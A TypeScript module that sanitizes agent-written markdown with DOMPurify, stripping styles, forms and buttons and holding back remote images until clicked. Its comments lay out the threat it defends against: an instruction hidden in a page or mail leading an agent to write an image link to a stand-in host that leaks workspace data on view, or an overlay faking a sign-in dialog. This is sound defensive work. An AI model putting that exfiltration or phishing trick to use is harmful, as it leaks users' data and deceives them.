import createDOMPurify from "dompurify";
import { t } from "./i18n";

/**
 * Markdown from the workspace as the inspector may show it: a chat's
 * answer, a file, a task's description, a contact's notes, a log. An agent
 * wrote it — and what the agent read may have told it what to write — so in
 * the page it is formatting and nothing else. Scripts and handlers go by the
 * sanitizer's defaults; this takes what those leave and a page does not owe
 * to text:
 *
 * - no `style`, `class` or `id`: with them a message lays itself over the
 *   app (`position:fixed; inset:0`, or the app's own `fixed inset-0`) and
 *   draws a dialog of its choosing there — "approve", "sign in again".
 *   A code block keeps its `language-…` class, the one marked writes.
 * - no form, no field, no button: a message does not ask for a password
 *   and send it somewhere. A task list's tick box stays, switched off, the
 *   way marked writes it (boards.tsx switches its own on again).
 *
 * - no picture from another site until the person asks for it (below).
 *
 * An instance of its own, so the hooks touch nothing else that sanitizes
 * (deck-text.ts: a slide keeps its styles, inside its scaled stage).
 */
const purify = createDOMPurify(window);

const LANGUAGE = /^language-[\w+#.-]+$/;

purify.addHook("uponSanitizeElement", (node, data) => {
  if (data.tagName !== "input") return;
  const el = node as Element;
  if ((el.getAttribute("type") ?? "").toLowerCase() !== "checkbox") el.remove();
});

purify.addHook("uponSanitizeAttribute", (_node, data) => {
  if (data.attrName !== "class") return;
  const kept = data.attrValue.split(/\s+/).filter((c) => LANGUAGE.test(c));
  if (kept.length) data.attrValue = kept.join(" ");
  else data.keepAttr = false;
});

purify.addHook("afterSanitizeAttributes", (node) => {
  if (node.nodeName !== "INPUT") return;
  for (const a of Array.from(node.attributes)) if (a.name !== "type" && a.name !== "checked") node.removeAttribute(a.name);
  node.setAttribute("disabled", "");
});

const OPTIONS = {
  FORBID_TAGS: ["style", "form", "button", "select", "option", "optgroup", "datalist", "textarea", "fieldset", "label", "dialog", "meter", "progress", "output"],
  FORBID_ATTR: ["style", "id", "name", "form", "formaction", "action", "srcset", "ping", "contenteditable", "tabindex", "popover", "popovertarget", "slot", "part"],
  ALLOW_DATA_ATTR: false,
};

/* ---------- pictures from elsewhere ---------- */

/**
 * A picture from another site is not loaded until the person asks for it.
 * Loading it is a request to that site, sent when the text is merely read —
 * and the address is the agent's to write: `![](https://elsewhere.example/p.png?what-it-just-read)`
 * takes something out of the workspace without a click, which is all an
 * instruction hidden in a page or a mail needs. So where the text shows a
 * picture from elsewhere there is a button naming the site; a click loads
 * that one address, for as long as the page is open. Pictures of the
 * workspace itself (this address, `data:`, `blob:`) show as before.
 *
 * Whatever else would fetch from elsewhere just by being shown — a video
 * and its poster, a table's background, a picture inside an SVG — is not
 * part of text and loses that address.
 */
const loaded = new Set<string>();

/** The address as the browser would fetch it, when that leaves this origin; "" when it stays. */
function elsewhere(value: string | null): string {
  if (!value) return "";
  let url: URL;
  try {
    url = new URL(value, document.baseURI);
  } catch {
    return "";
  }
  if (url.protocol === "data:" || url.protocol === "blob:") return "";
  return url.origin === location.origin ? "" : url.href;
}

const REMOTE = "remote-image";
const SVG_NS = "http://www.w3.org/2000/svg";
const FETCHED_BY_SHOWING = ["src", "poster", "background", "srcset", "data", "href", "xlink:href"];

/**
 * An SVG shape's paint may name a picture or another document — `mask="url(https://elsewhere/m.png)"`, `fill`,
 * `stroke`, `clip-path`, `filter`, the markers — and the browser fetches it like a picture. In text a shape
 * paints from its own drawing: a colour, a transform, `url(#gradient)`. Whatever else calls a function goes,
 * read the way CSS reads it: an escape can spell `url` (`\75rl(`), and `image-set(` needs no `url` at all.
 */
const OWN_PAINT = /^(rgba?|hsla?|hwb|lab|lch|oklab|oklch|color|translate[xy]?|rotate|scale[xy]?|matrix|skew[xy]?)$/i;
const SAYS_WORDS = /^(aria-.*|title|alt|lang|role|href|xlink:href|xlink:title)$/;
function paintsFromElsewhere(value: string): boolean {
  if (!value.includes("(")) return false;
  if (value.includes("\\")) return true;
  const rest = value.replace(/url\(\s*(["']?)#[\w-]+\1\s*\)/gi, "");
  for (const m of rest.matchAll(/([\w-]*)\s*\(/g)) if (!OWN_PAINT.test(m[1])) return true;
  return false;
}

function holdBack(html: string): string {
  if (!/<(img|video|audio|source|track|image|use|feimage|picture|svg)\b|\sbackground\s*=/i.test(html)) return html;
  const box = document.createElement("template");
  // oxlint-disable-next-line kw/trusted-html -- a template's content is inert, and this is DOMPurify's result
  box.innerHTML = html;
  for (const el of Array.from(box.content.querySelectorAll("*"))) {
    const tag = el.localName.toLowerCase();
    if (tag === "a") continue; // a link is followed by a click, not by being shown
    if (tag === "img") {
      const src = elsewhere(el.getAttribute("src"));
      if (!src || loaded.has(src)) continue;
      const button = document.createElement("button");
      button.type = "button";
      button.className = REMOTE;
      button.dataset.remoteSrc = src;
      for (const keep of ["alt", "title", "width", "height"]) if (el.hasAttribute(keep)) button.setAttribute(`data-${keep}`, el.getAttribute(keep)!);
      button.title = src;
      const alt = el.getAttribute("alt")?.trim();
      const host = new URL(src).host;
      button.textContent = alt ? t("{alt} — load picture from {host}", { alt, host }) : t("Load picture from {host}", { host });
      el.replaceWith(button);
      continue;
    }
    for (const name of FETCHED_BY_SHOWING) if (elsewhere(el.getAttribute(name))) el.removeAttribute(name);
    if (el.namespaceURI === SVG_NS) for (const a of Array.from(el.attributes)) if (!SAYS_WORDS.test(a.name) && paintsFromElsewhere(a.value)) el.removeAttribute(a.name);
  }
  return box.innerHTML;
}

/** The click that loads a held-back picture: wherever the text stands, so one listener for the page. */
function showOnClick(e: MouseEvent): void {
  const button = e.target instanceof Element ? e.target.closest<HTMLElement>(`button.${REMOTE}[data-remote-src]`) : null;
  if (!button) return;
  // A picture is often a link's content: the click is for the picture.
  e.preventDefault();
  e.stopPropagation();
  const src = button.dataset.remoteSrc!;
  loaded.add(src);
  const img = document.createElement("img");
  img.src = src;
  for (const keep of ["alt", "title", "width", "height"]) if (button.dataset[keep] !== undefined) img.setAttribute(keep, button.dataset[keep]!);
  button.replaceWith(img);
}
if (typeof document !== "undefined") document.addEventListener("click", showOnClick, true);

declare const safe: unique symbol;
/** HTML that may stand in the page: it came out of a sanitizer, or is a drawing of our own. Plain text is not assignable to it. */
export type SafeHtml = string & { readonly [safe]: true };
export const NO_HTML = "" as SafeHtml;
/**
 * The one way HTML gets into a component: `dangerouslySetInnerHTML={asHtml(x)}` (lint: kw/trusted-html). It takes
 * SafeHtml only, so what an agent wrote does not compile until it went through safeHtml().
 */
export const asHtml = (html: SafeHtml): { __html: string } => ({ __html: html });
/**
 * Says of HTML made here that it is safe: a sanitizer's result rewritten without taking in new text (link targets,
 * our own prefix), or a drawing whose every text is escaped where it is made. Never for text from elsewhere.
 */
export const vouchedHtml = (html: string): SafeHtml => html as SafeHtml;

/**
 * `html` (from marked) with nothing in it but formatting. `pictures: "all"` is for a sheet the person asked for
 * (the print export): there the pictures from elsewhere belong to the result.
 */
export const safeHtml = (html: string, opts: { pictures?: "all" } = {}): SafeHtml => {
  const clean = purify.sanitize(html, OPTIONS);
  return vouchedHtml(opts.pictures === "all" ? clean : holdBack(clean));
};
